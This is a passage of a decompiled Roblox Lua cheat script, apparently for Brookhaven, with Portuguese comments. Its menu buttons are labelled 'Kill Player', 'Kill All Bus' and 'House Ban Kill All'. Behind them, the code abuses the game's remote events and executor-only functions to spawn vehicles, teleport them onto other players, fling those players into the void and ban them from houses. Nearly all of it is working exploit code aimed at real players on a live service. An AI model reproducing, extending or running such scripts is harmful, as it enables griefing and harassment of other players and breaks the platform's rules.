						task.wait(0.6)
						v421:FireServer("PickingCar", "Semi")
					end

					local v426

					while true do
						task.wait()
						v426 = Vehicles:FindFirstChild(LocalPlayer2.Name .. "Car")

						if not v426 then
							continue
						end

						if v426.Parent then
							break
						end
					end

					ch:PivotTo(old)

					if v426:GetAttribute("vehicleName") ~= "Semi" then
						return v423()
					end

					local Body = v426:WaitForChild("Body")
					local Trailer = Body:WaitForChild("Trailer")

					if not (Trailer.PrimaryPart or Trailer:FindFirstChildWhichIsA("BasePart")) then
						return
					end

					local TrailerRelease = Body:WaitForChild("TrailerRelease")

					LocalPlayer2.Character:PivotTo(TrailerRelease.CFrame)

					local ClickDetector = TrailerRelease:FindFirstChildOfClass("ClickDetector")

					if ClickDetector then
						fireclickdetector(ClickDetector)
						task.wait(0.3)
					end

					local VehicleSeat = v426:WaitForChild("Seats"):WaitForChild("VehicleSeat")
					local Character2 = LocalPlayer2.Character or LocalPlayer2.CharacterAdded:Wait()

					repeat
						task.wait()
						Character2:PivotTo(VehicleSeat.CFrame)
					until Character2:WaitForChild("Humanoid").Sit

					return v426
				end

				local v433 = v423()

				if not v433 then
					return
				end

				local Trailer = v433.Body:FindFirstChild("Trailer")

				if not Trailer then
					return
				end

				local PrimaryPart = Trailer.PrimaryPart or Trailer:FindFirstChildWhichIsA("BasePart")

				if not PrimaryPart then
					return
				end

				local Character2 = v422.Character

				if not Character2 then
					return
				end

				Character2:FindFirstChild("Humanoid")

				local HumanoidRootPart2 = Character2:FindFirstChild("HumanoidRootPart")

				repeat
					task.wait()

					local Character3 = v422.Character

					if Character3 then
						local Humanoid2 = Character3:FindFirstChild("Humanoid")

						HumanoidRootPart2 = Character3:FindFirstChild("HumanoidRootPart")

						if Humanoid2 and HumanoidRootPart2 and not (Humanoid2.Health <= 0) then
							local v440 = HumanoidRootPart2.CFrame * CFrame.new(0, -1.6 + math.sin(tick() * 26) * 9, -2.2) + HumanoidRootPart2.Velocity / 2

							PrimaryPart.AssemblyLinearVelocity = HumanoidRootPart2.CFrame.LookVector * 920 + Vector3.new(0, 16500, 0)
							PrimaryPart.AssemblyAngularVelocity = Vector3.new(80, 120, 60)
							Trailer:PivotTo(v440)
						end
					end
				until HumanoidRootPart2.Velocity.Magnitude > 420 or not HumanoidRootPart2.Parent

				return
			end
		end

		warn("Não encontrou o jogador ou o personagem")
	end
	local function v441()
		if not u132 then
			print("Nenhum jogador selecionado!")

			return
		end

		local LocalPlayer2 = game.Players.LocalPlayer
		local Character2 = LocalPlayer2.Character
		local Humanoid2 = Character2:FindFirstChildOfClass("Humanoid")
		local HumanoidRootPart2 = Character2:FindFirstChild("HumanoidRootPart")
		local v446 = game.Workspace:FindFirstChild("001_Lots")
		local n10 = 0

		Check = function()
			if LocalPlayer2 and Character2 and Humanoid2 then
				if HumanoidRootPart2 and workspace.Vehicles then
					return true
				end
			end

			return false
		end

		local v448 = game.Players:FindFirstChild(u132)

		if v448 and v448.Character and Check() then
			if not v446:FindFirstChild(LocalPlayer2.Name .. "House") then
				local t28 = {}

				for _, child in pairs(v446:GetChildren()) do
					if child.Name == "For Sale" then
						for _, descendant in pairs(child:GetDescendants()) do
							if descendant:IsA("NumberValue") and descendant.Name == "Number" and descendant.Value < 25 and descendant.Value > 10 then
								table.insert(t28, {
									Lot = child,
									Number = descendant.Value
								})

								break
							end
						end
					end
				end

				if not (#t28 > 0) then
					print("Nenhuma casa disponÃ\u{AD}vel para compra!")

					return
				end

				local v454 = t28[math.random(1, #t28)]
				local Number = v454.Number
				local BuyHouse = v454.Lot:FindFirstChild("BuyHouse")

				if BuyHouse and BuyHouse:IsA("BasePart") then
					HumanoidRootPart2.CFrame = BuyHouse.CFrame + Vector3.new(0, -6, 0)
					task.wait(0.5)

					local ClickDetector = BuyHouse:FindFirstChild("ClickDetector")

					if ClickDetector then
						fireclickdetector(ClickDetector)
					end
				end

				task.wait(0.5)
				game:GetService("ReplicatedStorage"):WaitForChild("Remotes"):WaitForChild("Lot:BuildProperty"):FireServer(unpack({
					Number,
					"056_House"
				}))
			end

			task.wait(0.5)

			local v458 = v446:FindFirstChild(LocalPlayer2.Name .. "House")

			if v458 then
				task.wait(0.5)

				local v459

				for _, descendant in pairs(v458:GetDescendants()) do
					if descendant.Name == "Number" and descendant:IsA("NumberValue") then
						v459 = descendant
					end
				end

				task.wait(0.5)
				game:GetService("ReplicatedStorage").RE:FindFirstChild("1Gettin1gHous1e"):FireServer("PickingCustomHouse", "049_House", v459.Value)
			end

			task.wait(0.5)

			if not workspace.Vehicles:FindFirstChild(LocalPlayer2.Name .. "Car") and Check() then
				HumanoidRootPart2.CFrame = CFrame.new(1118.81, 75.998, -1138.61)
				task.wait(0.5)
				game:GetService("ReplicatedStorage").RE:FindFirstChild("1Ca1r"):FireServer("PickingCar", "SchoolBus")
				task.wait(0.5)

				local v462 = workspace.Vehicles:FindFirstChild(LocalPlayer2.Name .. "Car")

				task.wait(0.5)

				local VehicleSeat = v462:FindFirstChild("Body") and v462.Body:FindFirstChild("VehicleSeat")

				if VehicleSeat then
					repeat
						task.wait()
						HumanoidRootPart2.CFrame = VehicleSeat.CFrame * CFrame.new(0, math.random(-1, 1), 0)
					until Humanoid2.Sit
				end
			end

			task.wait(0.5)

			local v464 = workspace.Vehicles:FindFirstChild(LocalPlayer2.Name .. "Car")

			if v464 then
				if not Humanoid2.Sit then
					local VehicleSeat = v464:FindFirstChild("Body") and v464.Body:FindFirstChild("VehicleSeat")

					if VehicleSeat then
						repeat
							task.wait()
							HumanoidRootPart2.CFrame = VehicleSeat.CFrame * CFrame.new(0, math.random(-1, 1), 0)
						until Humanoid2.Sit
					end
				end

				local Character3 = v448.Character
				local Humanoid3 = Character3:FindFirstChildOfClass("Humanoid")
				local HumanoidRootPart3 = Character3:FindFirstChild("HumanoidRootPart")

				if Character3 and Humanoid3 and HumanoidRootPart3 and not Humanoid3.Sit then
					while not Humanoid3.Sit do
						task.wait()

						local function v469(p43, p44, p45)
							v464:SetPrimaryPartCFrame(CFrame.new(p43.Position) * p44 * p45)
						end

						n10 += 100
						v469(HumanoidRootPart3, CFrame.new(0, 1.5, 0) + Humanoid3.MoveDirection * HumanoidRootPart3.Velocity.Magnitude / 1.1, CFrame.Angles(math.rad(n10), 0, 0))
						v469(HumanoidRootPart3, CFrame.new(0, -1.5, 0) + Humanoid3.MoveDirection * HumanoidRootPart3.Velocity.Magnitude / 1.1, CFrame.Angles(math.rad(n10), 0, 0))
						v469(HumanoidRootPart3, CFrame.new(2.25, 1.5, -2.25) + Humanoid3.MoveDirection * HumanoidRootPart3.Velocity.Magnitude / 1.1, CFrame.Angles(math.rad(n10), 0, 0))
						v469(HumanoidRootPart3, CFrame.new(-2.25, -1.5, 2.25) + Humanoid3.MoveDirection * HumanoidRootPart3.Velocity.Magnitude / 1.1, CFrame.Angles(math.rad(n10), 0, 0))
						v469(HumanoidRootPart3, CFrame.new(0, 1.5, 0) + Humanoid3.MoveDirection * HumanoidRootPart3.Velocity.Magnitude / 1.1, CFrame.Angles(math.rad(n10), 0, 0))
						v469(HumanoidRootPart3, CFrame.new(0, -1.5, 0) + Humanoid3.MoveDirection * HumanoidRootPart3.Velocity.Magnitude / 1.1, CFrame.Angles(math.rad(n10), 0, 0))
					end

					task.wait(0.2)
					v464:SetPrimaryPartCFrame(CFrame.new(v446:FindFirstChild(LocalPlayer2.Name .. "House").HouseSpawnPosition.Position))
					task.wait(0.2)

					local v470 = workspace:FindPartsInRegion3(Region3.new(game.Players.LocalPlayer.Character.HumanoidRootPart.Position - Vector3.new(30, 30, 30), game.Players.LocalPlayer.Character.HumanoidRootPart.Position + Vector3.new(30, 30, 30)), game.Players.LocalPlayer.Character.HumanoidRootPart, math.huge)

					for _, v1 in pairs(v470) do
						if v1.Name == "HumanoidRootPart" then
							local t29 = {
								"BanPlayerFromHouse",
								game:GetService("Players"):FindFirstChild(v1.Parent.Name),
								v1.Parent
							}

							game:GetService("ReplicatedStorage").RE:FindFirstChild("1Playe1rTrigge1rEven1t"):FireServer(unpack(t29))
							game:GetService("ReplicatedStorage").RE:FindFirstChild("1Ca1r"):FireServer(unpack({ "DeleteAllVehicles" }))
						end
					end
				end
			end
		end
	end

	v126:AddSection({
		Name = "Couch sem ir até o alvo"
	})
	v126:AddButton({
		Name = "Kill Player",
		Callback = v199
	})
	v126:AddButton({
		Name = "Puxar Player",
		Callback = v172
	})
	v126:AddSection({
		Name = "Bus"
	})
	v126:AddButton({
		Name = "Kill Player",
		Callback = function()
			local Character2 = LocalPlayer.Character
			local HumanoidRootPart2 = Character2 and Character2:FindFirstChild("HumanoidRootPart")

			if not HumanoidRootPart2 then
				warn("Erro: HumanoidRootPart do jogador local não encontrado")

				return
			end

			local CFrame_ = HumanoidRootPart2.CFrame

			local function v477()
				local Vehicles = game.Workspace:FindFirstChild("Vehicles")

				if Vehicles then
					return Vehicles:FindFirstChild(LocalPlayer.Name .. "Car")
				end

				return nil
			end

			local v479 = v477()

			if not v479 then
				HumanoidRootPart2.CFrame = CFrame.new(1118.81, 75.998, -1138.61)
				task.wait(0.5)

				local RE = ReplicatedStorage:FindFirstChild("RE")

				if RE and RE:FindFirstChild("1Ca1r") then
					RE["1Ca1r"]:FireServer("PickingCar", "SchoolBus")
				end

				task.wait(1)
				v479 = v477()
			end

			if v479 then
				local VehicleSeat = v479:FindFirstChild("Body") and v479.Body:FindFirstChild("VehicleSeat")

				if VehicleSeat and Character2:FindFirstChildOfClass("Humanoid") and not Character2.Humanoid.Sit then
					while true do
						HumanoidRootPart2.CFrame = VehicleSeat.CFrame * CFrame.new(0, 2, 0)
						task.wait()

						if Character2.Humanoid.Sit then
							break
						elseif not v479.Parent then
							break
						end
					end

					if Character2.Humanoid.Sit or not v479.Parent then
						for _, child in pairs(v479.Body:GetChildren()) do
							if child:IsA("Seat") then
								child.CanTouch = true
							end
						end
					end
				end
			end

			spawn(function()
				while true do
					if not u132 then
						RunService.RenderStepped:Wait()

						continue
					end

					local v484 = Players2:FindFirstChild(u132)

					if not v484 then
						RunService.RenderStepped:Wait()

						continue
					end

					if not v484.Character then
						RunService.RenderStepped:Wait()

						continue
					end

					if not v484.Character:FindFirstChild("HumanoidRootPart") then
						RunService.RenderStepped:Wait()

						continue
					end

					local Humanoid2 = v484.Character:FindFirstChildOfClass("Humanoid")

					if Humanoid2 and Humanoid2.Sit then
						break
					end

					local HumanoidRootPart3 = v484.Character.HumanoidRootPart
					local v487 = tick() * 35

					v479:SetPrimaryPartCFrame(HumanoidRootPart3.CFrame * CFrame.new(math.sin(v487) * 4, 0, math.cos(v487) * 20))
					RunService.RenderStepped:Wait()
				end

				if Character2.Humanoid then
					v479:SetPrimaryPartCFrame(CFrame.new(Vector3.new(9999, -450, 9999)))
					print("Jogador sentou, levando ônibus para o void!")
					task.wait(0.2)

					local function v488()
						local Humanoid2 = Character2 and Character2:FindFirstChildWhichIsA("Humanoid")

						if Humanoid2 then
							Humanoid2:ChangeState(Enum.HumanoidStateType.Jumping)
						end
					end

					v488()
					print("Simulando pulo!")
					task.wait(0.5)
					HumanoidRootPart2.CFrame = CFrame_
					print("Player voltou para a posição inicial.")
				end
			end)
		end
	})
	v126:AddButton({
		Name = "Puxar Player",
		Callback = function()
			local Character2 = LocalPlayer.Character
			local HumanoidRootPart2 = Character2 and Character2:FindFirstChild("HumanoidRootPart")

			if not HumanoidRootPart2 then
				warn("Erro: HumanoidRootPart do jogador local não encontrado")

				return
			end

			local CFrame_ = HumanoidRootPart2.CFrame

			local function v493()
				local Vehicles = game.Workspace:FindFirstChild("Vehicles")

				if Vehicles then
					return Vehicles:FindFirstChild(LocalPlayer.Name .. "Car")
				end

				return nil
			end

			local v495 = v493()

			if not v495 then
				HumanoidRootPart2.CFrame = CFrame.new(1118.81, 75.998, -1138.61)
				task.wait(0.5)

				local RE = ReplicatedStorage:FindFirstChild("RE")

				if RE and RE:FindFirstChild("1Ca1r") then
					RE["1Ca1r"]:FireServer("PickingCar", "SchoolBus")
				end

				task.wait(1)
				v495 = v493()
			end

			if v495 then
				local VehicleSeat = v495:FindFirstChild("Body") and v495.Body:FindFirstChild("VehicleSeat")

				if VehicleSeat and Character2:FindFirstChildOfClass("Humanoid") and not Character2.Humanoid.Sit then
					while true do
						HumanoidRootPart2.CFrame = VehicleSeat.CFrame * CFrame.new(0, 2, 0)
						task.wait()

						if Character2.Humanoid.Sit then
							break
						elseif not v495.Parent then
							break
						end
					end
				end
			end

			spawn(function()
				while true do
					if not u132 then
						RunService.RenderStepped:Wait()

						continue
					end

					local v498 = Players2:FindFirstChild(u132)

					if not v498 then
						RunService.RenderStepped:Wait()

						continue
					end

					if not v498.Character then
						RunService.RenderStepped:Wait()

						continue
					end

					if not v498.Character:FindFirstChild("HumanoidRootPart") then
						RunService.RenderStepped:Wait()

						continue
					end

					local Humanoid2 = v498.Character:FindFirstChildOfClass("Humanoid")

					if Humanoid2 and Humanoid2.Sit then
						break
					end

					local HumanoidRootPart3 = v498.Character.HumanoidRootPart
					local v501 = tick() * 35

					v495:SetPrimaryPartCFrame(HumanoidRootPart3.CFrame * CFrame.new(math.sin(v501) * 4, 0, math.cos(v501) * 20))
					RunService.RenderStepped:Wait()
				end

				if Character2.Humanoid then
					v495:SetPrimaryPartCFrame(CFrame_)
					task.wait(0.7)
					ReplicatedStorage.RE:FindFirstChild("1Ca1r"):FireServer(unpack({ "DeleteAllVehicles" }))
				end
			end)
		end
	})
	v126:AddButton({
		Name = "Kill All Bus",
		Callback = function()
			local Players3 = game:GetService("Players")
			local Workspace = game:GetService("Workspace")
			local RunService2 = game:GetService("RunService")
			local ReplicatedStorage2 = game:GetService("ReplicatedStorage")
			local vector3 = Vector3.new(145.51, -374.09, 21.58)
			local CFrame_

			local function v508()
				local Vehicles = Workspace:FindFirstChild("Vehicles")

				if Vehicles then
					return Vehicles:FindFirstChild(Players3.LocalPlayer.Name .. "Car")
				end

				return nil
			end
			local function v510(p46, p47)
				while true do
					if not p46 then
						RunService2.RenderStepped:Wait()

						continue
					end

					local v511 = Players3:FindFirstChild(p46)

					if not v511 or not v511.Character then
						RunService2.RenderStepped:Wait()

						continue
					end

					if not v511.Character:FindFirstChild("HumanoidRootPart") then
						RunService2.RenderStepped:Wait()

						continue
					end

					local Humanoid2 = v511.Character:FindFirstChildOfClass("Humanoid")

					if Humanoid2 and Humanoid2.Sit then
						break
					end

					local HumanoidRootPart2 = v511.Character.HumanoidRootPart
					local v514 = tick() * 35
					local v515 = math.sin(v514) * 10
					local v516 = math.cos(v514) * 20
					local v517 = v508()

					if v517 then
						v517:SetPrimaryPartCFrame(HumanoidRootPart2.CFrame * CFrame.new(0, 0, v516))
					end

					RunService2.RenderStepped:Wait()
				end

				local v518 = v508()

				if v518 then
					v518:SetPrimaryPartCFrame(CFrame.new(vector3))
					print("Jogador sentou, levando ônibus para o void!")
					task.wait(0.2)

					local function v519()
						local Humanoid2 = Players3.LocalPlayer.Character and Players3.LocalPlayer.Character:FindFirstChildWhichIsA("Humanoid")

						if Humanoid2 then
							Humanoid2:ChangeState(Enum.HumanoidStateType.Jumping)
						end
					end

					v519()
					print("Simulando primeiro pulo!")
					task.wait(0.4)
					v519()
					print("Simulando segundo pulo!")
					task.wait(0.5)

					if CFrame_ then
						Players3.LocalPlayer.Character.HumanoidRootPart.CFrame = CFrame_
						print("Player voltou para a posição inicial Xique")
						task.wait(0.1)
						ReplicatedStorage2:WaitForChild("RE"):WaitForChild("1Ca1r"):FireServer(unpack({ "DeleteAllVehicles" }))
						print("Todos os veículos foram deletados!")
					end
				end

				if p47 then
					p47()
				end
			end
			local function v521(p48, p49)
				local LocalPlayer2 = Players3.LocalPlayer
				local Character2 = LocalPlayer2.Character or LocalPlayer2.CharacterAdded:Wait()
				local HumanoidRootPart2 = Character2:WaitForChild("HumanoidRootPart")

				CFrame_ = HumanoidRootPart2.CFrame

				local v525 = v508()

				if not v525 then
					HumanoidRootPart2.CFrame = CFrame.new(1118.81, 75.998, -1138.61)
					task.wait(0.5)

					local RE = ReplicatedStorage2:FindFirstChild("RE")

					if RE and RE:FindFirstChild("1Ca1r") then
						RE["1Ca1r"]:FireServer("PickingCar", "SchoolBus")
					end

					task.wait(1)
					v525 = v508()
				end

				if v525 then
					local VehicleSeat = v525:FindFirstChild("Body") and v525.Body:FindFirstChild("VehicleSeat")

					if VehicleSeat and Character2:FindFirstChildOfClass("Humanoid") and not Character2.Humanoid.Sit then
						while true do
							HumanoidRootPart2.CFrame = VehicleSeat.CFrame * CFrame.new(0, 2, 0)
							task.wait()

							if Character2.Humanoid.Sit then
								break
							elseif not v525.Parent then
								break
							end
						end
					end
				end

				spawn(function()
					v510(p48, p49)
				end)
			end
			local function v528(p50)
				if #p50 == 0 then
					return
				end

				v521(table.remove(p50, 1).Name, function()
					task.wait(0.5)
					v528(p50)
				end)
			end

			v528(Players3:GetPlayers())
		end
	})
	v126:AddButton({
		Name = "House Ban Kill",
		Callback = v441
	})
	v126:AddButton({
		Name = "House Ban kill All",
		Callback = function()
			local ReplicatedStorage2 = game:GetService("ReplicatedStorage")
			local Players3 = game:GetService("Players")
			local Workspace = game:GetService("Workspace")

			local function v532(p51)
				local LocalPlayer2 = game.Players.LocalPlayer
				local Character2 = LocalPlayer2.Character
				local Humanoid2 = Character2:FindFirstChildOfClass("Humanoid")
				local HumanoidRootPart2 = Character2:FindFirstChild("HumanoidRootPart")
				local v537 = game.Workspace:FindFirstChild("001_Lots")
				local n11 = 0
				local Vehicles = Workspace.Vehicles

				Check = function()
					if LocalPlayer2 and Character2 and Humanoid2 and HumanoidRootPart2 then
						if Vehicles then
							return true
						end
					end

					return false
				end

				if Check() then
					if not v537:FindFirstChild(LocalPlayer2.Name .. "House") then
						local v540

						for _, child in pairs(v537:GetChildren()) do
							if child.Name == "For Sale" then
								for _, descendant in pairs(child:GetDescendants()) do
									if descendant:IsA("NumberValue") and descendant.Name == "Number" and descendant.Value < 25 and descendant.Value > 10 then
										v540 = child

										break
									end
								end
							end
						end

						local BuyHouse = v540:FindFirstChild("BuyHouse")

						if BuyHouse and BuyHouse:IsA("BasePart") then
							HumanoidRootPart2.CFrame = BuyHouse.CFrame + Vector3.new(0, -6, 0)
							task.wait(0.5)

							local ClickDetector = BuyHouse:FindFirstChild("ClickDetector")

							if ClickDetector then
								fireclickdetector(ClickDetector)
							end
						end
					end

					task.wait(0.5)

					local v547 = v537:FindFirstChild(LocalPlayer2.Name .. "House")

					if v547 then
						task.wait(0.5)

						local v548

						for _, descendant in pairs(v547:GetDescendants()) do
							if descendant.Name == "Number" and descendant:IsA("NumberValue") then
								v548 = descendant
							end
						end

						task.wait(0.5)
						game:GetService("ReplicatedStorage").RE:FindFirstChild("1Gettin1gHous1e"):FireServer("PickingCustomHouse", "049_House", v548.Value)
					end

					task.wait(0.5)

					if not Vehicles:FindFirstChild(LocalPlayer2.Name .. "Car") and Check() then
						HumanoidRootPart2.CFrame = CFrame.new(1118.81, 75.998, -1138.61)
						task.wait(0.5)
						game:GetService("ReplicatedStorage").RE:FindFirstChild("1Ca1r"):FireServer("PickingCar", "SchoolBus")
						task.wait(0.5)

						local v551 = Vehicles:FindFirstChild(LocalPlayer2.Name .. "Car")

						task.wait(0.5)

						local VehicleSeat = v551:FindFirstChild("Body") and v551.Body:FindFirstChild("VehicleSeat")

						if VehicleSeat then
							repeat
								task.wait()
								HumanoidRootPart2.CFrame = VehicleSeat.CFrame * CFrame.new(0, math.random(-1, 1), 0)
							until Humanoid2.Sit
						end
					end

					task.wait(0.5)

					local v553 = Vehicles:FindFirstChild(LocalPlayer2.Name .. "Car")

					if v553 then
						if not Humanoid2.Sit then
							local VehicleSeat = v553:FindFirstChild("Body") and v553.Body:FindFirstChild("VehicleSeat")

							if VehicleSeat then
								repeat
									task.wait()
									HumanoidRootPart2.CFrame = VehicleSeat.CFrame * CFrame.new(0, math.random(-1, 1), 0)
								until Humanoid2.Sit
							end
						end

						local Character3 = p51.Character
						local Humanoid3 = Character3:FindFirstChildOfClass("Humanoid")
						local HumanoidRootPart3 = Character3:FindFirstChild("HumanoidRootPart")

						if Character3 and Humanoid3 and HumanoidRootPart3 and not Humanoid3.Sit then
							while not Humanoid3.Sit do
								task.wait()

								local function v558(p52, p53, p54)
									v553:SetPrimaryPartCFrame(CFrame.new(p52.Position) * p53 * p54)
								end

								n11 += 100
								v558(HumanoidRootPart3, CFrame.new(0, 1.5, 0) + Humanoid3.MoveDirection * HumanoidRootPart3.Velocity.Magnitude / 1.1, CFrame.Angles(math.rad(n11), 0, 0))
								v558(HumanoidRootPart3, CFrame.new(0, -1.5, 0) + Humanoid3.MoveDirection * HumanoidRootPart3.Velocity.Magnitude / 1.1, CFrame.Angles(math.rad(n11), 0, 0))
								v558(HumanoidRootPart3, CFrame.new(2.25, 1.5, -2.25) + Humanoid3.MoveDirection * HumanoidRootPart3.Velocity.Magnitude / 1.1, CFrame.Angles(math.rad(n11), 0, 0))
								v558(HumanoidRootPart3, CFrame.new(-2.25, -1.5, 2.25) + Humanoid3.MoveDirection * HumanoidRootPart3.Velocity.Magnitude / 1.1, CFrame.Angles(math.rad(n11), 0, 0))
								v558(HumanoidRootPart3, CFrame.new(0, 1.5, 0) + Humanoid3.MoveDirection * HumanoidRootPart3.Velocity.Magnitude / 1.1, CFrame.Angles(math.rad(n11), 0, 0))
								v558(HumanoidRootPart3, CFrame.new(0, -1.5, 0) + Humanoid3.MoveDirection * HumanoidRootPart3.Velocity.Magnitude / 1.1, CFrame.Angles(math.rad(n11), 0, 0))
							end

							task.wait(0.2)
							v553:SetPrimaryPartCFrame(CFrame.new(v537:FindFirstChild(LocalPlayer2.Name .. "House").HouseSpawnPosition.Position))
							task.wait(0.2)

							local v559 = workspace:FindPartsInRegion3(Region3.new(game.Players.LocalPlayer.Character.HumanoidRootPart.Position - Vector3.new(30, 30, 30), game.Players.LocalPlayer.Character.HumanoidRootPart.Position + Vector3.new(30, 30, 30)), game.Players.LocalPlayer.Character.HumanoidRootPart, math.huge)

							for _, v1 in pairs(v559) do
								if v1.Name == "HumanoidRootPart" then
									local t30 = {
										"BanPlayerFromHouse",
										game:GetService("Players"):FindFirstChild(v1.Parent.Name),
										v1.Parent
									}

									game:GetService("ReplicatedStorage").RE:FindFirstChild("1Playe1rTrigge1rEven1t"):FireServer(unpack(t30))
								end
							end
						end
					end
				end

				ReplicatedStorage2:WaitForChild("RE"):WaitForChild("1Ca1r"):FireServer(unpack({ "DeleteAllVehicles" }))
			end

			for _, player in pairs(Players3:GetPlayers()) do
				if player ~= Player then
					v532(player)
					task.wait(2)
				end
			end
		end
	})

	local LocalPlayer2 = game:GetService("Players").LocalPlayer

	local function v566(p55)
		local Players3 = setmetatable({}, {
			__index = function(p56, p57)
				return game:GetService(p57)
			end
		}).Players
		local LocalPlayer3 = Players3.LocalPlayer
		local Vehicles = workspace:WaitForChild("Vehicles")
		local cFrame = CFrame.new(-1173, 76, -1192)
		local v571 = game:GetService("ReplicatedStorage"):WaitForChild("RE"):WaitForChild("1Ca1r")
		local v572 = Players3:FindFirstChild(p55)

		if v572 then
			if v572.Character then
				local function v573()
					local v574 = workspace.Vehicles:FindFirstChild(LocalPlayer3.Name .. "Car")

					if not v574 or v574:GetAttribute("vehicleName") ~= "TowTruck" then
						v571:FireServer("DeleteAllVehicles")

						local Character2 = LocalPlayer3.Character or LocalPlayer3.CharacterAdded:Wait()
						local pivot = Character2:GetPivot()

						Character2:PivotTo(cFrame)
						task.wait(0.6)
						v571:FireServer("PickingCar", "TowTruck")

						while true do
							task.wait()
							v574 = Vehicles:FindFirstChild(LocalPlayer3.Name .. "Car")

							if not v574 then
								continue
							end

							if v574.Parent then
								break
							end
						end

						Character2:PivotTo(pivot)

						if v574:GetAttribute("vehicleName") ~= "TowTruck" then
							return v573()
						end
					end

					local VehicleSeat = v574:WaitForChild("Seats"):WaitForChild("VehicleSeat")
					local Character2 = LocalPlayer3.Character

					Character2 = Character2 or LocalPlayer3.CharacterAdded:Wait()

					repeat
						task.wait()
						Character2:PivotTo(VehicleSeat.CFrame)
					until Character2:WaitForChild("Humanoid").Sit

					return v574
				end

				local v579 = v573()

				if not v579 then
					return
				end

				local ModelMove = v579.Body:FindFirstChild("ModelMove")

				if not ModelMove then
					return
				end

				local PrimaryPart = ModelMove.PrimaryPart or ModelMove:FindFirstChildWhichIsA("BasePart")

				if not PrimaryPart then
					return
				end

				local Character2 = v572.Character

				if not Character2 then
					return
				end

				Character2:FindFirstChild("Humanoid")

				local HumanoidRootPart2 = Character2:FindFirstChild("HumanoidRootPart")

				repeat
					task.wait()

					local Character3 = v572.Character

					if Character3 then
						local Humanoid2 = Character3:FindFirstChild("Humanoid")

						HumanoidRootPart2 = Character3:FindFirstChild("HumanoidRootPart")

						if Humanoid2 and HumanoidRootPart2 and not (Humanoid2.Health <= 0) then
							local v586 = HumanoidRootPart2.CFrame * CFrame.new(0, -1.6 + math.sin(tick() * 26) * 9, -2.2) + HumanoidRootPart2.Velocity / 2

							PrimaryPart.AssemblyLinearVelocity = HumanoidRootPart2.CFrame.LookVector * 920 + Vector3.new(0, 16500, 0)
							PrimaryPart.AssemblyAngularVelocity = Vector3.new(80, 120, 60)
							ModelMove:PivotTo(v586)
						end
					end
				until HumanoidRootPart2.Velocity.Magnitude > 420 or not HumanoidRootPart2.Parent

				return
			end
		end

		warn("Não encontrou o jogador ou o personagem")
	end

	local Players3 = game:GetService("Players")
	local ReplicatedStorage2 = game:GetService("ReplicatedStorage")
	local RunService2 = game:GetService("RunService")
	local Workspace = game:GetService("Workspace")
	local LocalPlayer3 = Players3.LocalPlayer
	local v592 = ReplicatedStorage2:WaitForChild("RE"):WaitForChild("1Ca1r")

	local function v593(p58)
		if p58 and p58.Character then
			if LocalPlayer3.Character then
				local Character2 = LocalPlayer3.Character or LocalPlayer3.CharacterAdded:Wait()
				local Humanoid2 = Character2:FindFirstChildOfClass("Humanoid")
				local HumanoidRootPart2 = Character2:FindFirstChild("HumanoidRootPart")

				if Humanoid2 and HumanoidRootPart2 then
					local Position = HumanoidRootPart2.Position

					pcall(function()
						HumanoidRootPart2.Anchored = true
						HumanoidRootPart2.CFrame = CFrame.new(Vector3.new(1181.83, 76.08, -1158.83))
						task.wait(0.2)
						HumanoidRootPart2.Velocity = Vector3.zero
						HumanoidRootPart2.RotVelocity = Vector3.zero
						HumanoidRootPart2.Anchored = false
						Humanoid2:ChangeState(Enum.HumanoidStateType.GettingUp)
					end)
					task.wait(0.5)
					pcall(function()
						v592:FireServer("DeleteAllVehicles")
					end)
					task.wait(0.1)
					pcall(function()
						v592:FireServer("PickingCar", "SchoolBus")
					end)
					task.wait(1)

					local Vehicles = Workspace:FindFirstChild("Vehicles")

					if Vehicles then
						local v599 = Vehicles:FindFirstChild(LocalPlayer3.Name .. "Car")

						if v599 then
							pcall(function()
								HumanoidRootPart2.Anchored = true
								HumanoidRootPart2.CFrame = CFrame.new(Vector3.new(1171.15, 79.45, -1166.2))
								task.wait(0.2)
								HumanoidRootPart2.Velocity = Vector3.zero
								HumanoidRootPart2.RotVelocity = Vector3.zero
								HumanoidRootPart2.Anchored = false
								Humanoid2:ChangeState(Enum.HumanoidStateType.Seated)
							end)

							local now = tick()

							repeat
								if not (tick() - now < 10) then
									return
								end

								task.wait()
							until Humanoid2.Sit

							for _, descendant in ipairs(v599:GetDescendants()) do
								if descendant:IsA("BasePart") then
									descendant.CanCollide = false
									pcall(function()
										descendant:SetNetworkOwner(nil)
									end)
								end
							end

							local connection = RunService2.Stepped:Connect(function()
								for _, descendant in ipairs(Character2:GetDescendants()) do
									if descendant:IsA("BasePart") then
										descendant.CanCollide = false
									end
								end
							end)
							local now2 = tick()
							local BodyVelocity
							local u608 = true

							RunService2.Heartbeat:Connect(function()
								if not u608 or not p58 or not p58.Character then
									u608 = false

									return
								end

								local HumanoidRootPart3 = p58.Character:FindFirstChild("HumanoidRootPart")
								local Humanoid3 = p58.Character:FindFirstChild("Humanoid")

								if not HumanoidRootPart3 or not Humanoid3 or not HumanoidRootPart2 or not Humanoid2 then
									u608 = false

									return
								end

								local vector3 = Vector3.new(math.random(-10, 10), 0, math.random(-10, 10))

								pcall(function()
									v599:PivotTo(CFrame.new(HumanoidRootPart3.Position + vector3) * CFrame.Angles(math.rad(Workspace.DistributedGameTime * 12000), math.rad(Workspace.DistributedGameTime * 15000), math.rad(Workspace.DistributedGameTime * 18000)))
								end)

								local v612 = false

								for _, descendant in ipairs(v599:GetDescendants()) do
									if (descendant:IsA("Seat") or descendant:IsA("VehicleSeat")) and descendant.Occupant == Humanoid3 then
										v612 = true

										break
									end
								end

								if v612 or tick() - now2 > 10 then
									u608 = false
									pcall(function()
										v599:PivotTo(CFrame.new(Vector3.new(-59599, 2040070, -293391)))
									end)
									BodyVelocity = Instance.new("BodyVelocity")
									BodyVelocity.MaxForce = Vector3.new(math.huge, math.huge, math.huge)
									BodyVelocity.Velocity = Vector3.new(math.random(-5, 5), 5, math.random(-5, 5)).Unit * 1000000 + Vector3.new(0, 1000000, 0)
									BodyVelocity.Parent = HumanoidRootPart2
									task.wait(0.5)
									pcall(function()
										v592:FireServer("DeleteAllVehicles")
									end)

									if BodyVelocity then
										BodyVelocity:Destroy()
									end

									if connection then
										connection:Disconnect()
									end

									pcall(function()
										HumanoidRootPart2.Anchored = true
										HumanoidRootPart2.CFrame = CFrame.new(Position + Vector3.new(0, 5, 0))
										task.wait(0.2)
										HumanoidRootPart2.Velocity = Vector3.zero
										HumanoidRootPart2.RotVelocity = Vector3.zero
										HumanoidRootPart2.Anchored = false
										Humanoid2:ChangeState(Enum.HumanoidStateType.GettingUp)
									end)
								end
							end)

							return
